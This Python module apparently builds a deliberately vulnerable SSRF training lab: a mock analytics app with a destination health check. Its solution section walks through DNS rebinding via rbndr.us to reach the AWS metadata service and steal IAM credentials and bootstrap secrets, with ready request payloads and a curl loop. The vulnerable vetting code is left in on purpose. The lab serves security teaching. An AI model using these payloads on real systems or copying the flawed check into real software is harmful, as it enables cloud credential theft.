"""Ravelin Analytics - product analytics with streaming destinations."""

import core
from core import esc, html_resp, json_resp, redirect, now, ago, stamp

KEY = "ravelin"
NAME = "Ravelin Analytics"
PORT = 8301
THEME = "ravelin"
SERVER = "nginx/1.24.0"
TAGLINE = "product analytics - destination health check"
COOKIE = "rv_sess"

SOLUTION = {
    "title": "The destination is resolved once to vet it and again to fetch it, "
             "and the range check in between never learned about 169.254.0.0/16.",
    "severity": "critical",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://mokhansec.medium.com/bypassing-filters-ssrf-exploitation-via-"
              "dns-rebinding-with-just-1-in-30-successful-requests-2fdc3a9cfd7d",
    "accounts": [("i.novak@ravelin.io", "Workspace admin (you)")],
    "root_cause":
        "<p><code>_vet()</code> does the right shape of check and the wrong version of "
        "it, twice over.</p>"
        "<p>First, its reserved-range list covers loopback, RFC1918 and carrier-grade "
        "NAT but stops short of <code>169.254.0.0/16</code>. On any EC2 instance that "
        "one range is the entire prize, because it is where the instance metadata "
        "service lives.</p>"
        "<p>Second, and more interesting, the check resolves the hostname itself and "
        "then hands the original <em>hostname</em> to the HTTP client, which resolves "
        "it again. Two lookups, two independent answers. A name that alternates "
        "between a safe address and an interesting one turns every probe into a coin "
        "flip, and the check has no memory of what it approved.</p>",
    "code":
        "# apps/ravelin.py  ->  _blocked() / _vet()\n"
        "RESERVED = (\"127.\", \"10.\", \"192.168.\", \"0.\",\n"
        "            \"172.16.\", \"172.17.\", \"172.18.\", ... , \"172.31.\",\n"
        "            \"100.64.\")          # <-- 169.254.0.0/16 is not in this list\n"
        "\n"
        "def _vet(url):\n"
        "    ...\n"
        "    ip = core.resolve(host, NET)          # lookup #1, for the check\n"
        "    if _blocked(ip):\n"
        "        return \"destination resolves to a reserved address (%s)\" % ip, None\n"
        "    return None, None                     # no pin returned\n"
        "\n"
        "# ...and the caller then does:\n"
        "core.vfetch(url, NET, pin=pin)            # pin is None -> lookup #2",
    "steps": [
        "Sign in and open <b>Destinations</b>. Every row has a <b>Run check</b> button, "
        "and the result panel prints a status code, a latency and the first part of the "
        "response body. Anything that shows you a body from a URL you chose is worth "
        "ten minutes.",
        "Point a new destination at your Pingwire listener "
        "(<code>http://&lt;id&gt;.oast.pingwire.test/probe</code>) and run the check. "
        "The interaction lands on port 8320 with a <code>Ravelin-Probe/1.4</code> user "
        "agent, so the fetch is genuinely server-side.",
        "Try the obvious target: <code>http://169.254.169.254/latest/meta-data/</code>. "
        "Refused - <i>destination resolves to a reserved address</i>. Try the usual "
        "spellings too: <code>2130706433</code>, <code>0x7f000001</code>, "
        "<code>[::ffff:a9fe:a9fe]</code>, <code>127.1</code>. All refused, because a "
        "literal address gets normalised before the range check runs. This filter is "
        "better than most.",
        "So stop feeding it a literal and feed it a <i>name</i> instead. "
        "<code>rbndr.us</code> serves a hostname that answers with one of two addresses "
        "at random: <code>7f000001.a9fea9fe.rbndr.us</code> alternates between "
        "127.0.0.1 and 169.254.169.254. Probe "
        "<code>http://7f000001.a9fea9fe.rbndr.us/latest/meta-data/</code>.",
        "Most attempts come back refused (the vetting lookup landed on 127.0.0.1) or "
        "with a bland 403 from the edge (the vetting lookup was fine but the fetch "
        "landed on 127.0.0.1). Keep sending it. Roughly one in four returns 200 with a "
        "metadata index listing <code>ami-id</code>, <code>instance-id</code>, "
        "<code>iam/</code>. That is the moment the bug is confirmed.",
        "Walk the tree the same way. "
        "<code>/latest/meta-data/iam/security-credentials/</code> names the role, then "
        "<code>/latest/meta-data/iam/security-credentials/ravelin-ingest-prod</code> "
        "returns AccessKeyId, SecretAccessKey and Token. Finish on "
        "<code>/latest/user-data</code>, where the bootstrap script keeps the warehouse "
        "password and the signing secret in plain text.",
    ],
    "requests": [
        ("Confirm the fetch is server-side",
         "GET /api/v1/destinations/probe?endpoint=http://YOURID.oast.pingwire.test/probe"
         " HTTP/1.1\nHost: 127.0.0.1.nip.io:8301\nCookie: rv_sess=<session>"),
        ("Direct - refused in both builds",
         "GET /api/v1/destinations/probe?endpoint=http://169.254.169.254/latest/meta-data/"
         " HTTP/1.1\nHost: 127.0.0.1.nip.io:8301\nCookie: rv_sess=<session>"),
        ("The one to sit on in Repeater (send it ~10 times)",
         "GET /api/v1/destinations/probe?endpoint=http://7f000001.a9fea9fe.rbndr.us/"
         "latest/meta-data/ HTTP/1.1\nHost: 127.0.0.1.nip.io:8301\n"
         "Cookie: rv_sess=<session>"),
        ("The credentials",
         "GET /api/v1/destinations/probe?endpoint=http://7f000001.a9fea9fe.rbndr.us/"
         "latest/meta-data/iam/security-credentials/ravelin-ingest-prod HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8301\nCookie: rv_sess=<session>"),
        ("curl loop",
         "for i in $(seq 1 30); do curl -s "
         "'http://127.0.0.1.nip.io:8301/api/v1/destinations/probe?endpoint="
         "http://7f000001.a9fea9fe.rbndr.us/latest/meta-data/' "
         "-b 'rv_sess=<session>' | grep -o 'ami-id' && break; done"),
    ],
    "impact":
        "<p>Long-lived-enough IAM credentials for the role the ingest fleet runs as, "
        "plus the user-data bootstrap script containing the warehouse connection string "
        "and the HMAC signing secret used for customer webhooks. The role can read the "
        "raw event buckets for every workspace on the platform.</p>"
        "<p>In the field this took the reporter about thirty attempts to land, because "
        "real resolvers cache and the TTL fights you. Here it is closer to one in four: "
        "the vetting lookup and the fetch lookup each have to come up link-local.</p>",
    "fix":
        "<p>The patched build adds <code>169.254.0.0/16</code> to the reserved list - "
        "and, more importantly, stops trusting a hostname across two lookups. "
        "<code>_vet()</code> now returns the address it approved and the fetch is "
        "pinned to it, so there is no second resolution to win. A name that rebinds "
        "gets whichever answer was already vetted, every time.</p>",
}

UA = "Ravelin-Probe/1.4 (+https://ravelin.io/docs/destinations)"

CREDS = {
    "Code": "Success",
    "LastUpdated": "2026-08-18T04:12:07Z",
    "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLE4XKQ2NPWVJ",
    "SecretAccessKey": "9pQm/Xz2Rk4TfHb1yLdCvEa8NsWu0iJoZgKr3Yxt",
    "Token": "IQoJb3JpZ2luX2VjEJv//////////wEaCXVzLWVhc3QtMSJHMEUCIQDx7mK2"
             "aVnPq4TcRw8ZuLbFhJ0sYdEoAgNvKm1XeQIgW2pRt5cLxHnBvDkM9UyFaTz",
    "Expiration": "2026-08-18T10:41:52Z",
}

USER_DATA = """#!/bin/bash
set -euo pipefail
echo "ravelin ingest node bootstrap"
export WAREHOUSE_URL="postgres://ingest:Hn4-tQ8wZpLm2vXe@warehouse-prod.c7k2.us-east-1.rds.amazonaws.com:5432/events"
export EVENT_SIGNING_SECRET="rvl_sk_live_8f21c04d93de4f61b0aa2c7d5e19a4b1"
export SEGMENT_MIRROR_KEY="sgm_wk_Q1zR7yTnVb0KpLc4"
aws s3 cp s3://ravelin-ingest-config/prod/ingest.yaml /etc/ravelin/ingest.yaml
systemctl start ravelin-ingest
"""

EDGE_403 = ("<html><head><title>403 Forbidden</title></head><body>"
            "<center><h1>403 Forbidden</h1></center>"
            "<hr><center>ravelin-edge</center></body></html>")

NET = {
    "hosts": {
        "warehouse-prod.internal": "10.30.4.11",
        "flags.ravelin.internal": "10.30.4.19",
    },
    "services": {
        "169.254.169.254:80": core.aws_imds("ravelin-ingest-prod", CREDS, USER_DATA, {
            "/latest/meta-data/ami-id": "ami-0c5f88a6ba3e41d2b",
            "/latest/meta-data/instance-id": "i-0a9e9b8343511285d",
            "/latest/meta-data/instance-type": "c6i.4xlarge",
            "/latest/meta-data/hostname": "ip-10-30-4-118.ec2.internal",
            "/latest/meta-data/local-ipv4": "10.30.4.118",
            "/latest/meta-data/public-ipv4": "54.221.9.140",
            "/latest/meta-data/security-groups": "ravelin-ingest-sg\nravelin-common-sg",
            "/latest/meta-data/placement/": "availability-zone\nregion\n",
        }),
        "127.0.0.1:80": core.static_service({}, not_found_body=EDGE_403),
        "10.30.4.19:8080": core.static_service({
            "/flags": '{"new_funnel_ui": true, "sampling_pct": 12}'}),
    },
}

# The list the vetting check walks. Everything an ingest box should never talk
# to - except the one range that matters most on a cloud instance.
RESERVED = ("0.", "10.", "127.", "192.168.", "100.64.", "100.65.",
            "172.16.", "172.17.", "172.18.", "172.19.", "172.20.", "172.21.",
            "172.22.", "172.23.", "172.24.", "172.25.", "172.26.", "172.27.",
            "172.28.", "172.29.", "172.30.", "172.31.")


def _blocked(ip):
    return any(ip.startswith(p) for p in RESERVED)


def _vet(url):
    """Returns (refusal_or_None, pinned_ip_or_None)."""
    scheme, host, port, path = core.split_url(url)
    if scheme not in ("http", "https"):
        return "only http and https destinations are supported", None
    if not host:
        return "destination has no host", None
    literal = core.canon_ip(host)
    if literal:
        # A typed-in address is normalised first, so decimal, octal, hex and
        # IPv4-mapped IPv6 spellings all land in the same range check.
        if core.is_private(literal):
            return "destination resolves to a reserved address (%s)" % literal, None
        return None, None
    try:
        ip = core.resolve(host, NET)
    except core.DNSError:
        return "destination hostname does not resolve", None

    if core.fixed(KEY):
        if core.is_private(ip):
            return "destination resolves to a reserved address (%s)" % ip, None
        return None, ip                      # pin the fetch to what we vetted

    # shipped build
    if _blocked(ip):
        return "destination resolves to a reserved address (%s)" % ip, None
    return None, None                        # the client will resolve it again


def probe(url):
    refusal, pin = _vet(url)
    if refusal:
        return {"ok": False, "blocked": True, "error": refusal}
    f = core.vfetch(url, NET, timeout=6.0, source=NAME, pin=pin,
                    headers={"user-agent": UA, "accept": "*/*"})
    if f.error:
        return {"ok": False, "error": f.detail, "kind": f.error,
                "resolved": f.ip, "latency_ms": int(f.elapsed * 1000)}
    return {"ok": f.ok, "status": f.status, "resolved": f.ip,
            "content_type": f.ctype, "latency_ms": int(f.elapsed * 1000),
            "body": f.body[:4000]}


# ------------------------------------------------------------------- state

def seed():
    t = now()
    return {
        "workspace": {"name": "Ravelin Analytics", "plan": "Scale", "seats": 24,
                      "events_30d": 41_882_940},
        "users": {
            "i.novak@ravelin.io": {"id": "usr_4a71c0", "name": "Ilona Novak",
                                   "email": "i.novak@ravelin.io", "pw": core.PASSWORD,
                                   "role": "Workspace admin", "joined": t - 412 * 86400},
            "d.ferreira@ravelin.io": {"id": "usr_91be3d", "name": "Diogo Ferreira",
                                      "email": "d.ferreira@ravelin.io", "pw": core.PASSWORD,
                                      "role": "Analyst", "joined": t - 96 * 86400},
        },
        "destinations": [
            {"id": "dst_7c19", "name": "Warehouse mirror", "kind": "HTTP",
             "endpoint": "https://ingest.warehouse-partner.com/v2/events",
             "state": "healthy", "checked": t - 900, "events": 12_004_112},
            {"id": "dst_2f80", "name": "Marketing webhook", "kind": "Webhook",
             "endpoint": "https://hooks.brightloop.io/t/9f2ac1", "state": "healthy",
             "checked": t - 3600 * 3, "events": 884_210},
            {"id": "dst_be44", "name": "Slack alerts", "kind": "Webhook",
             "endpoint": "https://hooks.slack.com/services/T04/B07/xQ2", "state": "degraded",
             "checked": t - 86400, "events": 12_940},
        ],
        "events": [
            ("checkout_completed", 2_104_882, t - 600),
            ("page_viewed", 18_442_019, t - 240),
            ("signup_started", 402_118, t - 1800),
            ("trial_converted", 40_881, t - 7200),
            ("feature_flag_evaluated", 8_115_442, t - 300),
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


# ------------------------------------------------------------------ chrome

HEAD = """<style>
.rv-side{width:198px;flex:none;padding:18px 12px;border-right:1px solid var(--border);
 background:linear-gradient(180deg,#1b1830,#161329)}
.rv-brand{display:flex;align-items:center;gap:9px;font-weight:700;font-size:15px;
 padding:0 8px 16px;color:var(--text)}
.rv-mark{width:24px;height:24px;border-radius:7px;
 background:linear-gradient(135deg,#7c5cff,#c471ff)}
.rv-side a{display:block;padding:7px 10px;border-radius:8px;color:var(--muted);
 margin:1px 0;font-weight:520}
.rv-side a.on,.rv-side a:hover{background:rgba(124,92,255,.16);color:#fff;
 text-decoration:none}
.rv-out{white-space:pre-wrap;word-break:break-word;background:#0c0a16;
 border:1px solid var(--border);border-radius:8px;padding:12px 14px;font-size:12.5px;
 max-height:340px;overflow:auto;font-family:'JetBrains Mono',monospace}
.rv-spark{height:34px;display:flex;align-items:flex-end;gap:3px}
.rv-spark i{flex:1;background:linear-gradient(180deg,#7c5cff,#3b2d78);border-radius:2px}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Overview"), ("/events", "Events"),
           ("/destinations", "Destinations"), ("/team", "Team")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    body = ("<div class=\"side\"><div class=\"rv-side\">"
            "<div class=\"rv-brand\"><div class=\"rv-mark\"></div>Ravelin</div>"
            + links +
            "<div style=\"margin-top:24px;padding:0 10px\" class=\"tiny\">"
            "Workspace<br><b style=\"color:var(--text)\">"
            + esc(_db()["workspace"]["name"]) + "</b><br>"
            + esc(_db()["workspace"]["plan"]) + " plan</div></div>"
            "<div class=\"side-main\"><div class=\"topbar\">"
            "<b>" + esc(title) + "</b><div class=\"grow\"></div>"
            "<div class=\"flex\"><div class=\"avatar\">" + esc(core.initials(me["name"]))
            + "</div><span class=\"small\">" + esc(me["name"]) + "</span>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div></div>"
            "<div class=\"wrap\">" + inner + "</div></div></div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\">"
            "<div style=\"text-align:center;margin:0 0 22px\">"
            "<div class=\"rv-mark\" style=\"width:38px;height:38px;margin:0 auto 10px;"
            "border-radius:11px\"></div>"
            "<div style=\"font-size:19px;font-weight:700\">Ravelin</div>"
            "<div class=\"small\">Sign in to your workspace</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Work email</label>"
            "<input class=\"input\" name=\"email\" autofocus autocomplete=\"username\">"
            "</div><div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\" "
            "autocomplete=\"current-password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div>"
            "<p class=\"tiny\" style=\"text-align:center\">Ravelin Analytics &middot; "
            "v4.11.2</p></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


# ------------------------------------------------------------------ routes

def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("That email and password combination is not recognised.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/api/v1/destinations/probe":
        return json_resp(probe(req.q("endpoint")))

    if p == "/destinations":
        if req.method == "POST":
            url = req.f("endpoint", "").strip()
            name = req.f("name", "").strip() or "Untitled destination"
            if url:
                db["destinations"].append(
                    {"id": "dst_" + core.uid8()[:4], "name": name, "kind": "HTTP",
                     "endpoint": url, "state": "unchecked", "checked": 0, "events": 0})
            return redirect("/destinations")
        rows = []
        for d in db["destinations"]:
            cls = {"healthy": "ok", "degraded": "warn"}.get(d["state"], "")
            rows.append("<tr><td><b>" + esc(d["name"]) + "</b><div class=\"tiny mono\">"
                        + esc(d["id"]) + "</div></td>"
                        "<td class=\"mono small\" style=\"word-break:break-all\">"
                        + esc(d["endpoint"]) + "</td>"
                        "<td><span class=\"badge " + cls + "\">" + esc(d["state"])
                        + "</span></td>"
                        "<td class=\"small\">" + (ago(d["checked"]) if d["checked"]
                                                  else "never") + "</td>"
                        "<td class=\"right\"><button class=\"btn sm ghost\" "
                        "onclick=\"rvcheck(this,'" + esc(d["endpoint"]).replace("'", "")
                        + "')\">Run check</button></td></tr>")
        inner = ("<h1>Destinations</h1>"
                 "<p class=\"small\">Where Ravelin streams your event data. A health "
                 "check fetches the endpoint and reports what came back.</p>"
                 "<div class=\"card\"><table>"
                 "<tr><th>Destination</th><th>Endpoint</th><th>State</th>"
                 "<th>Last check</th><th></th></tr>" + "".join(rows) + "</table></div>"
                 "<div class=\"card\"><div class=\"card-h\">Add a destination</div>"
                 "<div class=\"card-b\"><form method=\"post\" class=\"grid g2\">"
                 "<div class=\"field\"><label>Name</label>"
                 "<input class=\"input\" name=\"name\" placeholder=\"Warehouse mirror\">"
                 "</div><div class=\"field\"><label>Endpoint URL</label>"
                 "<input class=\"input mono\" name=\"endpoint\" "
                 "placeholder=\"https://example.com/events\"></div>"
                 "<div><button class=\"btn\">Add destination</button></div>"
                 "</form></div></div>"
                 "<div class=\"card\" id=\"out\" style=\"display:none\">"
                 "<div class=\"card-h\">Health check result</div>"
                 "<div class=\"card-b\"><div class=\"rv-out\" id=\"outb\"></div></div>"
                 "</div>"
                 "<script>function rvcheck(btn,url){var o=document.getElementById('out'),"
                 "b=document.getElementById('outb');o.style.display='';"
                 "b.textContent='checking '+url+' ...';btn.disabled=true;"
                 "fetch('/api/v1/destinations/probe?endpoint='+encodeURIComponent(url))"
                 ".then(function(r){return r.text()}).then(function(t){"
                 "b.textContent=t;btn.disabled=false});}</script>")
        return _shell(me, "/destinations", "Destinations", inner)

    if p == "/events":
        rows = "".join("<tr><td class=\"mono\">" + esc(n) + "</td>"
                       "<td class=\"right\">" + format(c, ",") + "</td>"
                       "<td class=\"small\">" + ago(t) + "</td></tr>"
                       for n, c, t in db["events"])
        inner = ("<h1>Events</h1><div class=\"card\"><table>"
                 "<tr><th>Event</th><th class=\"right\">Last 30 days</th>"
                 "<th>Last seen</th></tr>" + rows + "</table></div>")
        return _shell(me, "/events", "Events", inner)

    if p == "/team":
        rows = "".join("<tr><td><div class=\"flex\"><div class=\"avatar\">"
                       + esc(core.initials(u["name"])) + "</div><div><b>"
                       + esc(u["name"]) + "</b><div class=\"tiny\">" + esc(u["email"])
                       + "</div></div></div></td><td>" + esc(u["role"]) + "</td>"
                       "<td class=\"small\">" + core.short_date(u["joined"]) + "</td></tr>"
                       for u in db["users"].values())
        inner = ("<h1>Team</h1><div class=\"card\"><table>"
                 "<tr><th>Member</th><th>Role</th><th>Joined</th></tr>"
                 + rows + "</table></div>")
        return _shell(me, "/team", "Team", inner)

    if p == "/":
        w = db["workspace"]
        bars = "".join("<i style=\"height:" + str(18 + (i * 7) % 82) + "%\"></i>"
                       for i in range(36))
        inner = ("<h1>Overview</h1>"
                 "<div class=\"grid g4\" style=\"margin:0 0 16px\">"
                 "<div class=\"card stat\"><div class=\"k\">Events, 30 days</div>"
                 "<div class=\"v\">" + format(w["events_30d"], ",") + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Destinations</div>"
                 "<div class=\"v\">" + str(len(db["destinations"])) + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Seats</div>"
                 "<div class=\"v\">" + str(w["seats"]) + "</div></div>"
                 "<div class=\"card stat\"><div class=\"k\">Plan</div>"
                 "<div class=\"v\" style=\"font-size:19px\">" + esc(w["plan"])
                 + "</div></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Ingest volume</div>"
                 "<div class=\"card-b\"><div class=\"rv-spark\">" + bars + "</div>"
                 "<div class=\"tiny\" style=\"margin-top:8px\">Last 36 hours</div>"
                 "</div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Recent activity</div>"
                 "<div class=\"card-b small\">Destination <b>Slack alerts</b> reported "
                 "degraded at " + stamp(now() - 86400) + ".<br>"
                 "Schema change on <b>checkout_completed</b> accepted "
                 + ago(now() - 3600 * 5) + ".</div></div>")
        return _shell(me, "/", "Overview", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
